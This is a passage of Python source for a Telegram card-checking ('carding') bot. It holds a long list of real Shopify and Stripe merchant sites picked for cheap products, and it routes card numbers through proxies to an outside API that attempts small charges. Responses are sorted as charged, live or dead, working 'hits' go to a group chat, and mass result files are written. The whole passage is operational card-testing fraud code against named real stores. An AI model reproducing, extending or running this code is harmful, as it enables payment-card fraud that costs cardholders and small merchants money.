        [Button.url("🔗 Join Chats", FORCE_JOIN_CHANNELS[2]["url"], style="primary")],
        [Button.inline("✅ Verify", b"verify_join", style="success")],
    ]

STRIPE_SITES = [
    "https://stashclub.ca",
    "https://grimart.fr",
    "https://nifteecircuits.com",
    "https://cozyhermit.myshopify.com",
    "https://stevemadden.com",
    "https://www.bellroy.com",
    "https://eleganceclass.cl",
    "https://www.lqm.co.uk",
    "https://yeehaa.co.nz",
    "https://salsalatina.dk",
    "https://www.hairhq.co.za",
    "https://coldrain.jp",
]

# Dead report থেকে NO VALID PRODUCTS WITH PRICE > 0 ও NO PAYMENT METHOD AVAILABLE বাদ দিয়ে,
# এবং rq.py লগ থেকে স্পষ্ট Price ও CARD_DECLINED সাইট যুক্ত করে ক্লিন লিস্ট:
_RAW_SHOPIFY_SITES = [
    "https://beerpraxis.com",
    "https://laywastegames.com",
    "https://poppingtons.com",
    "https://phoeniciasoap.com",
    "https://winepegs.com",
    "https://gidesignstore.com",
    "https://outdoorcharts.com",
    "https://theheartcut.com",
    "https://wittlowrymusic.com",
    "https://msoaps.com",
    "https://saratogaspicery.com",
    "https://wineslush.com",
    "https://shoponeway.com",
    "https://frankabouttea.com",
    "https://shopvitaminsea.com",
    "https://portuguesecheese.com",
    "https://aracelifarms.com",
    "https://tonittocakes.com",
    "https://moosehead.de",
    "https://greyseptember.co.uk",
    "https://hotplants.co.uk",
    "https://simplyjute.co.nz",
    "https://fundingdrive.ca",
    "https://duckduck.de",
    "https://heidwildgame.com",
    "https://smart-shop.us",
    "https://leparfait.co.uk",
    "https://tea2you.co.uk",
    "https://puzzlesgames.co.nz",
    "https://happyyak.ca",
    "https://teaspoon-tea.co.uk",
    "https://angelicteapot.ca",
    "https://amycooperceramics.co.uk",
    "https://thomas2u.co.uk",
    "https://mysticbrewteas.com",
    "https://ballwash.com",
    "https://wos-wit.com",
    "https://flyingarrowministries.com",
    "https://kuoser.com",
    "https://go-outfitters.com",
    "https://wolfeyedesigns.com",
    "https://safeish.com",
    "https://mybadco.com",
    "https://santegra.eu",
    "https://domainedes2anes.com",
    "https://twolittlefruits.com",
    "https://weartitos.com",
    "https://quebonito.com.mx",
    "https://coppus.com.br",
    "https://minimalisticboutique.myshopify.com",
    "https://desifashionstore.myshopify.com",
    "https://wardrobesteals.myshopify.com",
    "https://desiclosetstore.myshopify.com",
    "https://cheapjewelstore.myshopify.com",
    "https://oxidisedjewels.myshopify.com",
    "https://dailyjewelsdeal.myshopify.com",
    "https://budgetornaments.myshopify.com",
    "https://desibanglesstore.myshopify.com",
    "https://jewelleryunder499.myshopify.com",
    "https://budgetblingstore.myshopify.com",
    "https://affordableearrings.myshopify.com",
    "https://sastebazaar.myshopify.com",
    "https://cheapmakeupstore.myshopify.com",
    "https://cheapskincare99.myshopify.com",
    "https://discountbeautyhub.myshopify.com",
    "https://cheapbeautyprod.myshopify.com",
    "https://chickabug.com",
    "https://emandfriends.com",
    "https://cedarandpearl.com",
    "https://shopmercimilo.com",
    "https://sweethoneyclothing.com",
    "https://gatherhereonline.com",
    "https://littleappletreats.com",
    "https://ayakoandfamily.com",
    "https://worthwhilepaper.com",
    "https://maisonmiru.com",
    "https://pcadamsart.com",
    "https://forestceramic.com",
    "https://sonofasailor.co",
    "https://storicastudio.com",
    "https://jettyhome.com",
    "https://amelinarchive.com",
    "https://questionsaboutmebooks.com",
    "https://hawthornhandmade.com",
    "https://www.yanelota.com",
    "https://snatchlebits.com",
    "https://thebeeskneedlesgifts.etsy.com",
    "https://ko-fi.com/U7U61O6N04/shop",
    "https://larise.art/en",
    "https://tinabwood.ir",
    "https://www.apenasillustrator.com",
    "https://glaskunst-sachsen.de",
    "https://www.aviationtag.com",
    "https://www.13sedicesimi.com/negozio",
    "https://theinspiredstories.eu/collections/gifts-under-20",
    "https://blackopaldirect.com",
    "https://lovacpt.myshopify.com",
    "https://goodordering.com",
    "https://qzubnp-6q.myshopify.com",
    "https://soulandhands.myshopify.com",
    "https://thingsofthoughts.myshopify.com",
    "https://tamrakar.myshopify.com",
    "https://gul-dori.myshopify.com",
    "https://craftyladiesbeadboutique.myshopify.com",
    "https://creativatayshop.myshopify.com",
    "https://katieleamon.com",
    "https://tompigeon.com/collections/stationery",
    "https://happydashery.co.uk/collections/writing",
    "https://choosingkeeping.com",
    "https://3awellness.in",
    "https://chikko.in",
    "https://euvo.in",
    "https://wibi.com.kw",
    "https://albatel.com.kw",
    "https://danishmodernla-wtrub1tw.myshopify.com",
    "https://pierrecardinhome.myshopify.com",
    "https://truetoneskin.com",
    "https://0008f4-1f.myshopify.com",
    "https://basselectronics.myshopify.com",
    "https://prepuproducts.com",
    "https://kochstelle.myshopify.com",
    "https://deinhumandesign.at",
    "https://leahdagloria.com",
    "https://lunaticamilano.com",
    "https://raypurtdental.com.au",
    "https://surferssupplies.myshopify.com",
    "https://deluna.store",
    "https://spencer-speaks.myshopify.com",
    "https://robbieburns.com",
    "https://cocktailbombshop.com",
    "https://fritzhansen.fr",
    "https://monpetitpanda.com",
    "https://preservednature.nl",
    "https://thefloraldecorator.com.au",
    "https://asnxn.com",
    "https://luban-oasis.myshopify.com",
    "https://jctwx5-pz.myshopify.com",
    "https://abbeycrosslodge.co.za",
    "https://revupsports.com",
    "https://000091.myshopify.com",
    "https://opinel.cl",
    "https://sentinelsms.com",
    "https://highlandmoss.com",
    "https://monzato.com",
    "https://fritzhansen.com",
    "https://bushcraft-essentials.de",
    "https://fritzhansen.se",
    "https://knalnaarpotz.nl",
    "https://sacksketch.com",
    "https://arianagrande.shop",
    "https://dinoworld.nl",
    "https://medimarket.ca",
    "https://fritzhansen.be",
    "https://deepdiscountcd.com",
    "https://motivshop.com",
    "https://clicknbuy.online",
    "https://beyondoutlet.com",
    "https://anantkala.com",
    "https://mrcexecutivechairs.com",
    "https://casify.shop",
    "https://0006shop.myshopify.com",
    "https://bushbox.de",
    "https://0-11-2.myshopify.com",
    "https://imitationbazaar.com",
    "https://000eb2-55.myshopify.com",
    "https://kingswayclothing.com",
    "https://flooringsupplies.co.uk",
    "https://yyxy4q-w0.myshopify.com",
    "https://kraftshield.com",
    "https://morwall.com",
    "https://4vydj0-8b.myshopify.com",
    "https://fritzhansen.nl",
    "https://skagerak.dk",
    "https://uptopliving.com",
    "https://storealphaclothing.myshopify.com",
    "https://zx46a0-3z.myshopify.com",
    "https://luisamoretti.de",
    "https://wzyw8p-dz.myshopify.com",
    "https://studioluddite.com",
    "https://elementssupply.com",
    "https://0-5-yas-kiz-bebek-giysileri.myshopify.com",
    "https://flavourspatisserie.com",
    "https://walsingham.co",
    "https://fritzhansen.cz",
    "https://ap-john-cooper-clarke-gdg5tiyk.myshopify.com",
    "https://search.mybinding.com",
    "https://menstruatie-ondergoed.com",
    "https://infinity-games.store",
    "https://allprints.ca",
    "https://alltheplaces.shop",
    "https://all-about-sculpture.myshopify.com",
    "https://livplus.co.nz",
    "https://allthingsfoil.co.nz",
    "https://storyhorse.mx",
    "https://luckyandhappy.mx",
    "https://artigli.it",
    "https://kuny.es",
    "https://allindustrial.mx",
    "https://sayless.se",
    "https://all-quip.co.za",
    "https://onyxnails.pl",
    "https://cungx.dk",
    "https://atelieremeraude.ch",
    "https://michellescupcakes.ch",
    "https://demoi.ch",
    "https://pagebypage.co.id",
    "https://derivetribe.com.co",
    "https://twotwentytwo.com.co",
    "https://bevisible.com.co",
    "https://davidgotlib.be",
    "https://store.esu.lk",
    # নতুন rq.py লগ থেকে CARD_DECLINED + স্পষ্ট Price সাইটসমূহ
    "https://www.bitsofaustralia.com.au/en-us/collections/under-20",
    "https://craftedmarket.com.au/shop?collection=under20",
    "https://www.shopzuri.com/collections/under-15",
    "https://elbenwald.com/collections/gifts-under-10",
    "https://klooker.com",
    "https://mcphee.com",
    "https://urbanmakers.co.uk/makers/printsbyellie",
    "https://urbanmakers.co.uk/makers/gosia-grodzka-illustration",
    "https://urbanmakers.co.uk/makers/baldy-and-the-fidget",
    "https://urbanmakers.co.uk/makers/dickens-ink",
    "https://urbanmakers.co.uk/makers/note-to-myself",
    "https://urbanmakers.co.uk/makers/forge-thread",
    "https://urbanmakers.co.uk/makers/renush-leather-accessories",
    "https://urbanmakers.co.uk/makers/jasmine-chin-illustrator",
    "https://urbanmakers.co.uk/makers/amymadethis",
    "https://urbanmakers.co.uk/makers/linescapes",
    "https://urbanmakers.co.uk/makers/stuart-hicking-artwork",
    "https://urbanmakers.co.uk/makers/handmade-by-tinni",
    "https://urbanmakers.co.uk/makers/assez-collage",
    "https://urbanmakers.co.uk/makers/wee-clothing",
    "https://urbanmakers.co.uk/makers/blueprintjim",
    "https://urbanmakers.co.uk/makers/jolly-creative-workshop",
    "https://urbanmakers.co.uk/makers/bonnieglow",
    "https://urbanmakers.co.uk/makers/sister-glow",
    "https://yellowowlworkshop.com",
    "https://jennylemons.com",
    "https://riteofway.co",
    "https://frdv.art",
    "https://hellosips.com",
    "https://honeydepartment.org",
    "https://smallwonder.world",
    "https://strange-ways.com",
    "https://nationalparkprintshop.com",
    "https://batch1.com",
    "https://blastskates.com",
    "https://glimmergoddess.com",
    "https://seventhman.myshopify.com",
    "https://shop.sevencleanseas.com",
    "https://ff6dsr-bs.myshopify.com",
    "https://beardsgaardbarbers.com",
    "https://barkdna-com.myshopify.com",
    "https://majestyskis.com",
    "https://www.saine-cookware.com",
    "https://www.marttiini.fi",
    "https://missus.pt",
    "https://minnelea.it",
    "https://www.tamburins.com",
    "https://www.object.co.kr",
    "https://thejuneshop.com",
    "https://www.jaypore.com",
    "https://theburlappeople.com",
    "https://deshal.com",
    "https://www.aarong.com",
    "https://www.cittadesign.com",
    "https://nisa.co.nz",
    "https://maxhosa.africa",
    "https://shopsoko.com",
    "https://marketmeri.com",
    "https://maisonyoume.com",
    "https://www.doitcenter.com.pa",
    "https://x-phenix.com",
    "https://www.supermercadosrey.com",
    "https://www.novey.com.pa",
    "https://alkimia.ma",
    "https://thegreengeek.com",
    "https://rayaheritage.com",
    "https://hmongtownmarketplace.com",
    "https://thecrafthouse.vn",
    "https://pinedacovalin.com",
    "https://carlafernandez.com",
    "https://casabosques.net",
    "https://tallerluum.com",
    "https://insectashoes.com",
    "https://puro.com.ar",
    "https://coyotebags.cl",
    "https://savia.co",
    "https://www.lotodelsur.com",
]

_STRIPE_NORM = {s.rstrip("/").lower() for s in STRIPE_SITES}
_SEEN_SITES = set()
SHOPIFY_SITES = []
for _s in _RAW_SHOPIFY_SITES:
    _norm = _s.rstrip("/").lower()
    if _norm not in _SEEN_SITES and _norm not in _STRIPE_NORM:
        _SEEN_SITES.add(_norm)
        SHOPIFY_SITES.append(_s.rstrip("/"))
_RAW_SHOPIFY_SITES = list(SHOPIFY_SITES)

def is_hit_group_eligible(status, message):
    """হিট গ্রুপে শুধু Charged এবং আসল Live (INSUFFICIENT_FUNDS ইত্যাদি) যাবে; OTP_REQUIRED কখনোই যাবে না।"""
    msg_up = str(message or "").upper()
    if "OTP_REQUIRED" in msg_up or "3DS" in msg_up or "3D_SECURE" in msg_up or "AUTHENTICATION_REQUIRED" in msg_up:
        return False
    if status == "Charged":
        return True
    if status == "Approved":
        return any(k in msg_up for k in ("INSUFFICIENT_FUNDS", "INCORRECT_CVC", "INVALID_CVC", "AVS_FAILED", "INCORRECT_ZIP", "CVV_MATCH"))
    return False

def normalize_gateway(raw_gate, stripe_mode=False, prefer_shopify=False):
    g = str(raw_gate or "").strip()
    gu = g.upper()
    if prefer_shopify and not stripe_mode:
        if "STRIPE" in gu:
            return "Stripe"
        return "Shopify"
    KNOWN_GATEWAYS = [
        ("SHOPIFY", "Shopify"),
        ("STRIPE", "Stripe"),
        ("MOLLIE", "Mollie"),
        ("TAP", "Tap Payments"),
        ("SQUARE", "Square"),
        ("ADYEN", "Adyen"),
        ("RAZORPAY", "Razorpay"),
        ("PAYPAL", "PayPal"),
        ("BRAINTREE", "Braintree"),
        ("AUTHORIZE", "Authorize.Net"),
        ("CHECKOUT.COM", "Checkout.com"),
        ("KLARNA", "Klarna"),
        ("CYBERSOURCE", "CyberSource"),
        ("WORLDPAY", "Worldpay"),
    ]
    for key, clean_name in KNOWN_GATEWAYS:
        if key in gu:
            return clean_name
    if stripe_mode:
        return "Stripe"
    return "Shopify" if prefer_shopify else (g if g else "Shopify")

def _normalize_issue_signature(msg):
    s = str(msg or "").upper().strip()
    s = re.sub(r'https?://[^\s\)\'"]+', 'URL', s)
    s = re.sub(r'host=[\'"]?[^\s\)\'"]+', 'HOST', s)
    s = re.sub(r'port=\d+', 'PORT', s)
    s = re.sub(r'read timeout=\d+', 'TIMEOUT', s)
    s = re.sub(r'\s+', ' ', s)
    return s[:120]

async def safe_answer(event, text=None, alert=False):
    try:
        if text is None:
            await event.answer()
        else:
            await event.answer(text, alert=alert)
    except Exception:
        pass

def format_response_for_user(uid, message):
    raw_msg = str(message or "UNKNOWN").strip()
    if is_admin(uid):
        return raw_msg
    cleaned = re.sub(r'https?://[^\s\)\'"]+', 'HIDDEN_API', raw_msg, flags=re.IGNORECASE)
    cleaned = re.sub(r'host=[\'"]?[^\s\)\'"]+', 'host=HIDDEN_API', cleaned, flags=re.IGNORECASE)
    cleaned = re.sub(r'\b[a-z0-9-]+\.onrender\.com\b', 'HIDDEN_API', cleaned, flags=re.IGNORECASE)
    return cleaned

def should_skip_single(uid, message, require_gateway=None):
    msg_up = str(message or "").upper()
    if not is_admin(uid):
        blocked_for_users = [
            'CONNECTIONPOOL', 'HTTPCONNECTIONPOOL', 'HTTPSCONNECTIONPOOL',
            'READ TIMED OUT', 'TIMED OUT', 'TIMEOUT', 'MAX RETRIES EXCEEDED',
            'ONRENDER.COM', 'HIDDEN_API'
        ]
        if any(k in msg_up for k in blocked_for_users):
            return True
    return False

# ============================================================
#  SMART PROXY + LOWEST PRODUCT (&variant_id=) + GOOD POOL ROTATION
# ============================================================
def sync_check_card_request(url):
    try:
        headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)',
            'Accept-Encoding': 'gzip, deflate'
        }
        resp = requests.get(url, timeout=REQUEST_TIMEOUT, headers=headers)
        if resp.status_code != 200:
            return {"error": f"HTTP {resp.status_code}"}
        return resp.json()
    except Exception as e:
        return {"error": str(e)[:120]}

async def single_attempt_request(card, sites, proxies, worker_id, attempt_shift=0, require_gateway=None, preferred_site=None, prefer_shopify=False):
    if not sites: return {'status': 'Error', 'message': 'No sites', 'card': card, 'site': '-'}
    if not proxies: return {'status': 'Error', 'message': 'No working proxies', 'card': card, 'site': '-'}

    card = card.strip()
    if len(card.split('|')) != 4:
        return {'status': 'Dead', 'message': 'Invalid card format', 'card': card, 'site': '-'}

    effective_api_idx = (worker_id + attempt_shift) % len(API_URLS)
    api_url = API_URLS[effective_api_idx]

    raw_proxy = pick_smart_proxy(proxies, worker_id, attempt_shift)
    if raw_proxy is None:
        return {'status': 'Error', 'message': 'All proxies dead/throttled', 'card': card, 'site': '-'}
    proxy = format_proxy(raw_proxy)

    tried_high = set()
    site = preferred_site if preferred_site else pick_smart_site(sites)
    low_prod = await discover_lowest_product_price(site)

    if not preferred_site:
        for _ in range(6):
            if low_prod and low_prod.get("usd", 0.0) > MAX_LOW_PRICE_USD:
                tried_high.add(site)
                site = pick_smart_site(sites, exclude_sites=tried_high)
                low_prod = await discover_lowest_product_price(site)
            else:
                break

    var_id = (low_prod or {}).get("variant_id", "")
    if var_id:
        url = f"{api_url}?site={site}&cc={card}&proxy={proxy}&variant_id={quote(var_id)}"
    else:
        url = f"{api_url}?site={site}&cc={card}&proxy={proxy}"

    raw = await asyncio.to_thread(sync_check_card_request, url)

    if not isinstance(raw, dict):
        return {'status': 'Error', 'message': 'INVALID_API_RESPONSE', 'card': card, 'site': site}

    if "error" in raw:
        err_txt = str(raw['error']).upper()
        register_bad_proxy(raw_proxy)
        if any(k in err_txt for k in ['HTTP 502', '502', 'HTTP 503', '503', 'HTTP 404', '404', 'HTTP 429', '429', 'READ TIMED OUT', 'TIMED OUT', 'SITE ERROR', 'SESSION TOKEN', 'SESSION_TOKEN']):
            register_site_strike(site, hard=False)
        return {'status': 'Error', 'message': raw['error'], 'card': card, 'site': site}

    msg = str(
        raw.get('Response') or raw.get('response') or raw.get('message') or raw.get('msg') or 'DECLINED'
    ).upper().strip()

    raw_api_price = str(raw.get('Price') or raw.get('price') or '').strip()
    if low_prod and low_prod.get("price_raw"):
        price = format_price_display(low_prod["price_raw"])
    elif raw_api_price:
        price = format_price_display(raw_api_price)
    else:
        price = '1.20 USD'

    raw_gate = str(raw.get('Gate') or raw.get('gateway') or 'Shopify').strip()
    stripe_mode = bool(require_gateway and require_gateway.lower() == "stripe")

    is_charged = (
        str(raw.get('Charged', 'False')).strip().lower() in ('true', '1', 'yes')
        or str(raw.get('is_charged', 'False')).strip().lower() in ('true', '1', 'yes')
        or str(raw.get('paid', 'False')).strip().lower() in ('true', '1', 'yes')
    )
    is_approved_flag = str(raw.get('Approved', 'False')).strip().lower() in ('true', '1', 'yes')

    CHARGED_KEYWORDS = [
        'ORDER_PLACED', 'ORDER_CONFIRMED', 'ORDER_PAID', 'ORDER_COMPLETED',
        'ORDER_SUCCESS', 'ORDER_SUCCEEDED', 'ORDER_CREATED', 'ORDER_PROCESSED',
        'ORDER_APPROVED', 'ORDER_ACCEPTED',
        'PAYMENT_SUCCESSFUL', 'PAYMENT_SUCCEEDED', 'PAYMENT_COMPLETE', 'PAYMENT_COMPLETED',
        'PAYMENT_CONFIRMED', 'PAYMENT_APPROVED', 'PAYMENT_DONE', 'PAYMENT_RECEIVED',
        'PAYMENT_CAPTURED', 'PAYMENT_ACCEPTED',
        'CHARGE_SUCCEEDED', 'CHARGE_SUCCESSFUL', 'CHARGE_COMPLETED', 'CHARGE_PAID',
        'CHARGED_SUCCESSFULLY', 'CARD_CHARGE', 'CARD_CHARGED', 'CHARGED',
        'AMOUNT_CHARGED', 'CAPTURED', 'CAPTURE_SUCCEEDED', 'CAPTURE_SUCCESSFUL',
        'PAID_IN_FULL', 'PAID_SUCCESS', 'PAID_SUCCESSFULLY', 'SUCCESS_CHARGE',
        'SUCCESSFULLY_CHARGED',
        'CHECKOUT_COMPLETED', 'CHECKOUT_SUCCESS', 'CHECKOUT_SUCCEEDED',
        'CHECKOUT_PAID', 'CHECKOUT_COMPLETE', 'CHECKOUT_DONE',
        'TXN_APPROVED', 'TXN_SUCCESS', 'TXN_SUCCEEDED', 'TXN_COMPLETED',
        'TRANSACTION_SUCCESSFUL', 'TRANSACTION_SUCCEEDED', 'TRANSACTION_APPROVED',
        'TRANSACTION_COMPLETED',
        'INVOICE_PAID', 'SETTLED', 'SETTLEMENT_SUCCEEDED',
        'THANK_YOU', 'THANK YOU', 'COMPLETED', 'RECEIPT'
    ]

    site_curr = low_prod.get("currency", "USD") if low_prod else _infer_site_currency(site)
    usd_price = extract_usd_price(price, default_currency=site_curr)
    if usd_price > 0:
        SITE_PRICE_CACHE[site] = usd_price
        if usd_price > MAX_LOW_PRICE_USD:
            HIGH_PRICE_SITES.add(site)
        else:
            HIGH_PRICE_SITES.discard(site)

    gate = normalize_gateway(raw_gate, stripe_mode=stripe_mode, prefer_shopify=prefer_shopify)

    if is_charged or any(k in msg for k in CHARGED_KEYWORDS):
        record_good_site(site)
        record_good_proxy(raw_proxy)
        return {'status': 'Charged', 'message': msg, 'card': card, 'site': site, 'gateway': gate, 'price': price}

    if require_gateway and gate.lower() != require_gateway.lower():
        if stripe_mode:
            return {'status': 'Error', 'message': f'SKIP_STRIPE_FALLBACK ({gate})', 'card': card, 'site': site, 'gateway': gate, 'price': price}
        return {'status': 'Error', 'message': f'SKIP_GATEWAY ({gate})', 'card': card, 'site': site, 'gateway': gate, 'price': price}

    DEAD_KEYWORDS = [
        'INCORRECT_ADDRESS', 'INVALID_NUMBER',
        'PAYONEER CHECKOUT NATIVE CARDS', 'PAYONEER CHECKOUT', 'PAYONEER',
        'PICK_UP_CARD', 'INVALID_CURRENCY',
        'FRAUD_SUSPECTED', 'SUSPECTED_FRAUD', 'HIGH_RISK', 'FRAUD_DETECTED', 'RISK_REJECTED',
        'MISMATCHED_BILL',
        'NO DELIVERY AVAILABLE', 'SHIPS LOCALLY ONLY',
        'PROCESSING_ERROR',
        'DELIVERY_ADDRESS',
        'INVALID_PAYMENT_METHOD',
        'INCORRECT_NUMBER',
    ]
    if any(k in msg for k in DEAD_KEYWORDS) or any(k in raw_gate.upper() for k in ['PAYONEER CHECKOUT NATIVE CARDS', 'PAYONEER CHECKOUT', 'PAYONEER']):
        record_good_site(site)
        record_good_proxy(raw_proxy)
        return {'status': 'Dead', 'message': msg, 'card': card, 'site': site, 'gateway': gate, 'price': price}

    HARD_SITE_ERROR_KEYWORDS = [
        'AMOUNT_TOO_SMALL',
        'EMPTY_CART', 'CART_ERROR',
        'TAX_TAX_INCLUSIVITY', 'TAX_MISMATCH',
        'DELIVERY_NO_DELIVERY', 'NO_DELIVERY_STRATEGY',
        'VALIDATION_CUSTOM', 'SITE_ERROR', 'SITE ERROR', 'HTTP ERROR',
        'HTTP 404', '404', 'HTTP 502', '502', 'HTTP 403', '403', 'HTTP 530', '530', 'HTTP 429', '429',
        'SESSION TOKEN NOT FOUND', 'SESSION_TOKEN_NOT_FOUND', 'FAILED TO GET SESSION TOKEN',
        'INVALID_PURCHASE_TYPE', 'ARTIFACT_DISSATISFACTION',
        'CAPTCHA', 'CLOUDFLARE',
        'TLS: HANDSHAKE FAILURE', 'MINIMUM QUANTITY'
    ]
    if any(k in msg for k in HARD_SITE_ERROR_KEYWORDS):
        register_site_strike(site, hard=False)
        return {'status': 'Error', 'message': msg, 'card': card, 'site': site, 'price': price, 'gateway': gate}

    SOFT_GATEWAY_REJECT_KEYWORDS = [
        'GATEWAY_UNAVAILABLE', 'PROPOSED_GATEWAY',
        'PAYMENTS_PROPOSED_GATEWAY_UNAVAILABLE',
        'PAYMENTS_PAYMENT_FLEXIBILITY_TERMS_ID_MISMATCH',
        'TERMS_ID_MISMATCH', 'WAITING_PENDING_TERMS'
    ]
    if any(k in msg for k in SOFT_GATEWAY_REJECT_KEYWORDS):
        register_site_strike(site, hard=False)
        return {'status': 'Dead', 'message': msg, 'card': card, 'site': site, 'gateway': gate, 'price': price}

    LIVE_KEYWORDS = [
        'OTP_REQUIRED', '3DS', '3D_SECURE', 'ACTION_REQUIRED', 'AUTHENTICATION_REQUIRED',
        'INSUFFICIENT_FUNDS', 'INCORRECT_CVC', 'INVALID_CVC', 'SECURITY_CODE',
        'INCORRECT_ZIP', 'AVS_FAILED', 'CCN', 'CVV_MATCH', 'CARD_APPROVED', 'APPROVED'
    ]
    if any(k in msg for k in LIVE_KEYWORDS) or (is_approved_flag and msg != 'CARD_DECLINED'):
        if "OTP_REQUIRED" in msg and usd_price > MAX_LOW_PRICE_USD:
            return {'status': 'Dead', 'message': f'OTP_REQUIRED_HIGH_AMOUNT ({price})', 'card': card, 'site': site, 'gateway': gate, 'price': price}
        if "OTP_REQUIRED" not in msg:
            record_good_site(site)
        record_good_proxy(raw_proxy)
        return {'status': 'Approved', 'message': msg, 'card': card, 'site': site, 'gateway': gate, 'price': price}

    record_good_site(site)
    record_good_proxy(raw_proxy)
    return {'status': 'Dead', 'message': msg, 'card': card, 'site': site, 'gateway': gate, 'price': price}

async def check_card_worker(card, sites, proxies, worker_id, require_gateway=None, preferred_site=None, prefer_shopify=False):
    res = await single_attempt_request(
        card, sites, proxies, worker_id,
        attempt_shift=0, require_gateway=require_gateway, preferred_site=preferred_site, prefer_shopify=prefer_shopify
    )

    if res['status'] == 'Error' and MAX_ERROR_RETRIES > 0:
        first_sig = _normalize_issue_signature(res.get('message'))
        await asyncio.sleep(0.02)
        retry_res = await single_attempt_request(
            card, sites, proxies, worker_id,
            attempt_shift=1, require_gateway=require_gateway, preferred_site=None, prefer_shopify=prefer_shopify
        )
        if retry_res['status'] == 'Error':
            retry_sig = _normalize_issue_signature(retry_res.get('message'))
            if first_sig and retry_sig and first_sig == retry_sig:
                retry_res['status'] = 'Dead'
                retry_res['message'] = f"{retry_res.get('message')} (SAME_ISSUE_DEAD)"
        res = retry_res

    return res

# ---------- OUTPUT ----------
async def send_hit_to_group(user_id, card, message, gateway, hit_type, price="1.20 USD", title=None):
    if not HIT_GROUP_ID or HIT_GROUP_ID == -1001234567890: return
    if not is_hit_group_eligible(hit_type, message):
        return
    try:
        try:
            ent = await bot.get_entity(user_id)
            user_link = format_username(username=getattr(ent, "username", None), user_id=user_id, display=getattr(ent, "first_name", None) or "User")
        except Exception: user_link = format_username(user_id=user_id, display="User")

        header = "Hit : Charged 🧃✨" if hit_type == "Charged" else "Hit : Live 🌟🎀"
        raw_line = _escape((message or "UNKNOWN")[:80])
        p_disp = _escape(format_price_display(price))
        clean_gw = normalize_gateway(gateway)
        safe_gw = _escape(clean_gw)

        hit_msg = (
            f'&lt; COME HIT &gt; 🤝\n\n'
            f'<b>{header}</b>\n'
            f'<b>Gate :</b> {safe_gw} • {p_disp}\n'
            f'<b>Raw :</b> <code>{raw_line}</code>\n'
            f'<b>User :</b> {user_link}\n'
            f'<b>Owner :</b> {owner_link()}'
        )
        await bot.send_message(HIT_GROUP_ID, premium_emoji(hit_msg), parse_mode='html', link_preview=False)
    except Exception as e: logging.warning(f"Hit group send failed: {e}")

async def send_check_result(target_chat_id, card, status, message, gateway, price, elapsed, checker_name, title=None):
    try:
        bin_num = card.split('|')[0][:6]
        bin_info = await get_bin_info(card.split('|')[0])
        brand, ctype, level, bank, country, ccode, flag = bin_info
        p_disp = _escape(format_price_display(price))

        status_labels = {
            'Charged':  'Charged 🧃✨',
            'Approved': 'Approved 🌟🎀',
            'Dead':     'Declined 🚫',
            'Error':    'Error ⚠️'
        }
        owner_line = f'\n<b>Owner :</b> {owner_link()}' if status in ('Charged', 'Approved') else ''
        safe_resp = _escape((message or "UNKNOWN")[:100])
        clean_gw = normalize_gateway(gateway)
        safe_gw = _escape(clean_gw)
        safe_title = _escape(title if title else clean_gw)

        result_msg = (
            f'<b>{safe_title}</b> ✨\n\n'
            f'<b>Card :</b> <code>{_escape(card)}</code>\n'
            f'<b>Status :</b> {status_labels.get(status, _escape(status))}\n'
            f'<b>Response :</b> <code>{safe_resp}</code>\n'
            f'<b>Gate :</b> {safe_gw} • {p_disp}\n\n'
            f'<b>Bin :</b> <code>{_escape(bin_num)}</code>\n'
            f'<b>Country :</b> {_escape(country)} {_escape(flag)}\n'
            f'<b>Issuer :</b> {_escape(bank)}\n'
            f'<b>Type :</b> {_escape(brand)} - {_escape(ctype)} - {_escape(level)}\n\n'
            f'<b>T/t :</b> {round(elapsed, 2)}s | <b>Proxy :</b> Live ☁️\n'
            f'<b>User :</b> {checker_name}{owner_line}'
        )

        sent = await bot.send_message(target_chat_id, premium_emoji(result_msg), parse_mode='html', link_preview=False)
        if status == "Charged" and AUTO_PIN_CHARGED:
            try: await bot.pin_message(target_chat_id, sent.id, notify=False)
            except: pass
    except Exception as e: logging.warning(f"Check result send failed: {e}")

async def send_key_redeem_hit(user_id, plan, span_label):
    try:
        try:
            ent = await bot.get_entity(user_id)
            user_link = format_username(username=getattr(ent, "username", None), user_id=user_id, display=getattr(ent, "first_name", None) or "User")
        except Exception: user_link = format_username(user_id=user_id, display="User")
        text = (
            f'{BOT_ICON}  <b>Key Claimed 🔑</b>\n'
            f'────────────\n'
            f'👤 <b>User ➳</b> {user_link}\n'
            f'⭐ <b>Plan ➳</b> {_escape(plan)}\n'
            f'📅 <b>Duration ➳</b> {_escape(span_label)}\n'
            f'────────────\n'
            f'👑 <b>Owner ➳</b> {owner_link()}'
        )
        msg_html = premium_emoji(text)
        if HIT_GROUP_ID and HIT_GROUP_ID != -1001234567890:
            try: await bot.send_message(HIT_GROUP_ID, msg_html, parse_mode='html', link_preview=False)
            except: pass
    except Exception as e: logging.warning(f"Key redeem hit failed: {e}")

# ---------- MASS PROGRESS & RESULT FILE BUILDER ----------
MASS_SESSIONS = {}

async def build_mass_progress(ar, plan, gateway="Shopify", cmd_tag="/msh"):
    elapsed = time.time() - ar['start_time']; mins, secs = divmod(int(elapsed), 60); hours, mins = divmod(mins, 60)
    time_str = f"{hours}H {mins}M {secs}S" if hours else (f"{mins}M {secs}S" if mins else f"{secs}S")
    text = (f"📌 <b>Gate ➳</b> {_escape(gateway)} Mass ({_escape(cmd_tag)})\n🔥 <b>Progress ➳</b> {ar['checked']}/{ar['total']}\n🌟 <b>Live ➳</b> {len(ar['approved'])}\n🧃 <b>Charged ➳</b> {len(ar['charged'])}\n🚫 <b>Dead ➳</b> {len(ar['dead'])}\n⚠️ <b>Errors ➳</b> {len(ar['error'])}\n⏱️ <b>Time ➳</b> {time_str}\n🚩 <b>User ➳</b> {await get_checker_mention(ar['uid'])}\n💠 <b>Dev ➳</b> {dev_link()}")
    return premium_emoji(text)

def get_mass_keyboard(): return [[Button.inline("Stop", b"mass_stop", style="danger")]]

def build_mass_result_file(ar, session_id):
    out_path = f"msh_result_{session_id}.txt"
    lines = []

    def append_section(title, items):
        if not items:
            return
        lines.append(f"================ {title} ({len(items)}) ================")
        for item in items:
            card_str = item.get('card', '-')
            msg_str = item.get('message', 'UNKNOWN')
            site_str = item.get('site', '-')
            lines.append(f"{card_str} = {msg_str} | Site: {site_str}")
        lines.append("")

    append_section("CHARGED", ar['charged'])
    append_section("LIVE / APPROVED", ar['approved'])
    append_section("DEAD / DECLINED", ar['dead'])
    append_section("ERRORS", ar['error'])

    if not lines:
        lines.append("No cards checked.")

    with open(out_path, 'w', encoding='utf-8') as f:
        f.write("\n".join(lines).strip() + "\n")
    return out_path

# ---------- RUNNERS ----------
